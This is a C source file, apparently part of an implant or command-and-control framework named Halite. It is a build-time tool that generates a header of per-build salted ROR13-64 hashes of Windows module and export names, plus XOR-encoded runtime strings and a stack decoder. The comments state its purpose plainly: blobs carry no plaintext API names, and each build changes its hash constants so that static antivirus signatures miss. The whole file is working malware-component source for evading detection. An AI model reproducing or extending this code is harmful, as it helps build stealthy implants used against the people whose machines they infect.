/*
 * mkhash - build-time generator for the implant's import-hash table.
 *
 * Reads src/api_names.def (the ONE list of exports the implant resolves -
 * shared with src/pic_api.c, so the two can never drift) and emits the
 * generated $(BUILD)/gen/pic_hash.h:
 *
 *   - PIC_HASH_SEED / PIC_XOR_KEY: per-build constants derived from the
 *     HALITE_HASH_SALT argument (hex "0x..." or decimal; 0 = fixed defaults).
 *     The server's payload builder passes a fresh random salt per build, so
 *     no two blobs share a hash surface (per-build hash randomization, the
 *     Huntress trick) - a static signature over hash constants misses on
 *     the next build.
 *   - PIC_MOD_<token> / PIC_HASH_<slot>: salted ROR13-64 hashes of every
 *     module name and export name. The PIC loader matches exports by hash
 *     only - no strcmp, and no plaintext names anywhere in the blob.
 *   - g_pic_x_<name>[] / g_pic_x_<name>_len: XOR-encoded chunks of every
 *     runtime string (optional modules, GDI+ entry points, ...), decoded
 *     onto the stack by pic_xor_decode() at the point of use.
 *   - g_pic_opt_modules[]: the modules the PIC loader pulls in when the
 *     host process never loaded them.
 *
 * The hash function emitted below MUST stay identical to the one the
 * generator itself computes with (same ROR13-64 convention: rotate, then
 * xor the next byte, seeded with PIC_HASH_SEED) - it is emitted into the
 * header rather than hand-mirrored in pic_api.h precisely so the two can
 * only drift together with this file.
 *
 * Usage:  mkhash [salt] > pic_hash.h
 * The Makefile drives it with $(HOSTCC) for the $(GEN)/pic_hash.h rule:
 *   cc -O2 -std=c11 -o gen/mkhash tools/mkhash.c
 *   gen/mkhash 0xdeadbeef > gen/pic_hash.h
 */

#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define MAX_ENTRIES 256
#define MAX_STRINGS 128
#define MAX_IDENT   64

/* Salt derivation tags (mix64 avalanches them, so even small salts give
 * uncorrelated seed/key pairs). */
#define SEED_TAG 0x9E3779B97F4A7C15ULL
#define KEY_TAG  0xD6E8FEB86659FD93ULL

typedef struct {
    const char *slot;   /* api table field name (== constant suffix) */
    const char *export; /* export name that gets hashed */
    const char *mod;    /* module token (bare, no ".dll") */
} entry;

typedef struct {
    const char *text;  /* literal string content */
    char ident[MAX_IDENT]; /* sanitized identifier form ("." -> "_") */
    int optmod;        /* part of g_pic_opt_modules[]? */
} xstring;

static entry g_entries[MAX_ENTRIES];
static int g_entry_count;
static xstring g_strings[MAX_STRINGS];
static int g_string_count;

static uint64_t g_seed;
static uint64_t g_key;

static void die(const char *fmt, ...)
{
    va_list ap;
    fprintf(stderr, "mkhash: ");
    va_start(ap, fmt);
    vfprintf(stderr, fmt, ap);
    va_end(ap);
    fputc('\n', stderr);
    exit(1);
}

/* ---- collection (X-macro hooks over api_names.def) ---- */

static void add_entry(const char *slot, const char *export, const char *mod)
{
    if (g_entry_count >= MAX_ENTRIES) {
        die("too many api entries (>%d)", MAX_ENTRIES);
    }
    g_entries[g_entry_count].slot = slot;
    g_entries[g_entry_count].export = export;
    g_entries[g_entry_count].mod = mod;
    g_entry_count++;
}

static void sanitize(const char *text, char *out, size_t cap)
{
    size_t o = 0;
    for (; *text && o + 1 < cap; text++) {
        char c = *text;
        int ok = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
                 (c >= '0' && c <= '9') || c == '_';
        out[o++] = ok ? c : '_';
    }
    out[o] = '\0';
}

static void add_string(const char *text, int optmod)
{
    for (int i = 0; i < g_string_count; i++) {
        if (strcmp(g_strings[i].text, text) == 0) {
            return; /* dedup: "ntdll.dll" & co. appear in both roles */
        }
    }
    if (g_string_count >= MAX_STRINGS) {
        die("too many runtime strings (>%d)", MAX_STRINGS);
    }
    xstring *s = &g_strings[g_string_count];
    s->text = text;
    sanitize(text, s->ident, sizeof(s->ident));
    s->optmod = optmod;
    for (int i = 0; i < g_string_count; i++) {
        if (strcmp(g_strings[i].ident, s->ident) == 0) {
            die("runtime string identifiers collide: \"%s\" vs \"%s\"",
                g_strings[i].text, text);
        }
    }
    g_string_count++;
}

/* Expand the shared name list exactly once. The hooks are plain calls here
 * (pic_api.c expands the same list into table initializers instead). */
static void collect_names(void)
{
#define HALITE_API(slot)                 add_entry(#slot, #slot, "kernel32");
#define HALITE_API_MOD(slot, mod)        add_entry(#slot, #slot, #mod);
#define HALITE_API_ALIAS(slot, exp, mod) add_entry(#slot, exp, #mod);
#define HALITE_OPTMOD(s)                 add_string(s, 1);
#define HALITE_STR(s)                    add_string(s, 0);
#include "../src/api_names.def"
#undef HALITE_API
#undef HALITE_API_MOD
#undef HALITE_API_ALIAS
#undef HALITE_OPTMOD
#undef HALITE_STR
}

/* ---- hashing (must match the emitted pic_hash64/pic_hash64_ci) ---- */

#define ROR13(v) (((v) >> 13) | ((v) << (64 - 13)))

static uint64_t hash_cs(const char *s)
{
    uint64_t h = g_seed;
    while (*s) {
        h = ROR13(h) ^ (uint64_t)(unsigned char)*s++;
    }
    return h;
}

static uint64_t hash_ci(const char *s)
{
    uint64_t h = g_seed;
    while (*s) {
        unsigned char c = (unsigned char)*s++;
        if (c >= 'A' && c <= 'Z') {
            c = (unsigned char)(c + 32);
        }
        h = ROR13(h) ^ (uint64_t)c;
    }
    return h;
}

/* splitmix64 finalizer: avalanches the salt so adjacent salts give
 * uncorrelated seed/key pairs. */
static uint64_t mix64(uint64_t x)
{
    x ^= x >> 33;
    x *= 0xff51afd7ed558ccdULL;
    x ^= x >> 33;
    x *= 0xc4ceb9fe1a85ec53ULL;
    x ^= x >> 33;
    return x;
}

/* ---- emission ---- */

static void emit_hash(uint64_t v)
{
    printf("0x%016llxULL", (unsigned long long)v);
}

/* Encode one string: chunk i is the little-endian load of
 * text[i*8 .. i*8+8) (zero-padded), xorred with the per-build key. */
static void emit_xstr(const xstring *s)
{
    size_t n = strlen(s->text);
    size_t chunks = (n + 7) / 8;
    printf("#define g_pic_x_%s_len %zu\n", s->ident, n);
    printf("static const uint64_t PIC_UNUSED g_pic_x_%s[] = {\n    ",
           s->ident);
    for (size_t i = 0; i < chunks; i++) {
        unsigned char buf[8] = {0};
        size_t take = n - i * 8;
        if (take > 8) {
            take = 8;
        }
        memcpy(buf, s->text + i * 8, take);
        uint64_t c;
        memcpy(&c, buf, 8); /* host is little-endian like the blob */
        c ^= g_key;
        printf("0x%016llxULL%s", (unsigned long long)c,
               i + 1 < chunks ? ", " : "");
    }
    printf("};\n\n");
}

static void emit_opt_modules(void)
{
    int count = 0;
    for (int i = 0; i < g_string_count; i++) {
        if (g_strings[i].optmod) {
            count++;
        }
    }
    printf("/* Modules the PIC loader LoadLibrary()s when the host process\n"
           " * never did (order: as listed in api_names.def). */\n");
    printf("static const pic_xstr PIC_UNUSED g_pic_opt_modules[] = {\n");
    for (int i = 0; i < g_string_count; i++) {
        if (g_strings[i].optmod) {
            printf("    { g_pic_x_%s, g_pic_x_%s_len },\n",
                   g_strings[i].ident, g_strings[i].ident);
        }
    }
    printf("};\n");
    printf("#define PIC_OPT_MODULE_COUNT %d\n\n", count);
}

int main(int argc, char **argv)
{
    collect_names();

    uint64_t salt = 0;
    if (argc > 2) {
        fprintf(stderr, "usage: %s [salt]\n", argv[0]);
        return 2;
    }
    if (argc == 2) {
        salt = strtoull(argv[1], NULL, 0);
    }
    g_seed = mix64(salt ^ SEED_TAG);
    g_key = mix64(salt ^ KEY_TAG);

    /* Distinct module tokens, in first-use order. */
    const char *mods[MAX_ENTRIES];
    int mod_count = 0;
    for (int i = 0; i < g_entry_count; i++) {
        int seen = 0;
        for (int j = 0; j < mod_count; j++) {
            if (strcmp(mods[j], g_entries[i].mod) == 0) {
                seen = 1;
                break;
            }
        }
        if (!seen) {
            if (mod_count >= MAX_ENTRIES) {
                die("too many module tokens");
            }
            mods[mod_count++] = g_entries[i].mod;
        }
    }

    size_t max_len = 0;
    for (int i = 0; i < g_string_count; i++) {
        size_t n = strlen(g_strings[i].text);
        if (n > max_len) {
            max_len = n;
        }
    }

    printf("/* pic_hash.h - GENERATED by tools/mkhash from src/api_names.def;\n"
           " * do not edit. Regenerated on every build (see the Makefile).\n"
           " *\n"
           " * salt: %s  ->  seed 0x%016llx, xor key 0x%016llx\n"
           " * %d api entries, %d runtime strings, %d modules.\n"
           " */\n",
           argc == 2 ? argv[1] : "0 (fixed defaults)",
           (unsigned long long)g_seed, (unsigned long long)g_key,
           g_entry_count, g_string_count, mod_count);
    printf("#ifndef IMPLANT_GEN_PIC_HASH_H\n#define IMPLANT_GEN_PIC_HASH_H\n\n");
    printf("#include <stdint.h>\n\n");
    printf("#define PIC_UNUSED __attribute__((unused))\n\n");
    printf("#define PIC_HASH_SEED 0x%016llxULL\n",
           (unsigned long long)g_seed);
    printf("#define PIC_XOR_KEY  0x%016llxULL\n\n",
           (unsigned long long)g_key);

    printf("/* ROR13-64 - the hash convention shared with tools/mkhash.c.\n"
           " * Per byte: rotate, then xor. Case-insensitive variant folds\n"
           " * ASCII upper -> lower (module names come off the PEB in mixed\n"
           " * case). */\n");
    printf("#define PIC_ROR13(v) (((v) >> 13) | ((v) << (64 - 13)))\n\n");
    printf("static inline uint64_t pic_hash64(const char *s)\n{\n");
    printf("    uint64_t h = PIC_HASH_SEED;\n");
    printf("    while (*s) {\n");
    printf("        h = PIC_ROR13(h) ^ (uint64_t)(unsigned char)*s++;\n");
    printf("    }\n");
    printf("    return h;\n}\n\n");
    printf("static inline uint64_t pic_hash64_ci(const char *s)\n{\n");
    printf("    uint64_t h = PIC_HASH_SEED;\n");
    printf("    while (*s) {\n");
    printf("        unsigned char c = (unsigned char)*s++;\n");
    printf("        if (c >= 'A' && c <= 'Z') {\n");
    printf("            c = (unsigned char)(c + 32);\n");
    printf("        }\n");
    printf("        h = PIC_ROR13(h) ^ (uint64_t)c;\n");
    printf("    }\n");
    printf("    return h;\n}\n\n");

    printf("/* Module name hashes: pic_hash64_ci(\"<token>.dll\"). */\n");
    for (int i = 0; i < mod_count; i++) {
        char full[80];
        snprintf(full, sizeof(full), "%s.dll", mods[i]);
        printf("#define PIC_MOD_%s ", mods[i]);
        emit_hash(hash_ci(full));
        printf("\n");
    }
    printf("\n/* Export name hashes: pic_hash64(\"<export>\"). Suffix is the\n"
           " * api table slot field (api_names.def); PIC_HASH_stricmp is the\n"
           " * hash of \"_stricmp\" because the slot name differs. */\n");
    for (int i = 0; i < g_entry_count; i++) {
        printf("#define PIC_HASH_%s ", g_entries[i].slot);
        emit_hash(hash_cs(g_entries[i].export));
        printf("\n");
    }
    printf("\n");

    printf("/* XOR-encoded runtime strings. Chunks are little-endian 8-byte\n"
           " * loads of the string (zero-padded), xorred with PIC_XOR_KEY;\n"
           " * pic_xor_decode() materializes them onto the stack at the point\n"
           " * of use, so the blob carries no plaintext for any of them.\n"
           " * Longest encoded string: %zu bytes. */\n",
           max_len);
    for (int i = 0; i < g_string_count; i++) {
        emit_xstr(&g_strings[i]);
    }

    printf("/* Encoded-string descriptor + stack decoder. */\n");
    printf("typedef struct {\n");
    printf("    const uint64_t *chunks; /* PIC_XOR_KEY-encoded */\n");
    printf("    unsigned len;           /* decoded length, bytes (no NUL) */\n");
    printf("} pic_xstr;\n\n");
    printf("/* Materialize *s* into *out* (must hold s->len + 1 bytes);\n"
           " * NUL-terminates. */\n");
    printf("static inline void pic_xor_decode(char *out, const pic_xstr *s)\n");
    printf("{\n");
    printf("    for (unsigned i = 0; i < s->len; i += 8) {\n");
    printf("        uint64_t c = s->chunks[i >> 3] ^ PIC_XOR_KEY;\n");
    printf("        const unsigned char *src = (const unsigned char *)&c;\n");
    printf("        unsigned n = s->len - i;\n");
    printf("        if (n > 8) {\n");
    printf("            n = 8;\n");
    printf("        }\n");
    printf("        for (unsigned j = 0; j < n; j++) {\n");
    printf("            out[i + j] = (char)src[j];\n");
    printf("        }\n");
    printf("    }\n");
    printf("    out[s->len] = '\\0';\n");
    printf("}\n\n");
    printf("/* Decode helper for call sites: PIC_XSTR(buf, name) materializes\n"
           " * the api_names.def string whose identifier form is *name*. */\n");
    printf("#define PIC_XSTR(dst, name) \\\n");
    printf("    pic_xor_decode((dst), &(pic_xstr) { g_pic_x_##name, g_pic_x_##name##_len })\n");
    printf("#define PIC_XSTR_MAX_LEN %zu\n\n", max_len);

    emit_opt_modules();

    printf("#endif /* IMPLANT_GEN_PIC_HASH_H */\n");
    return 0;
}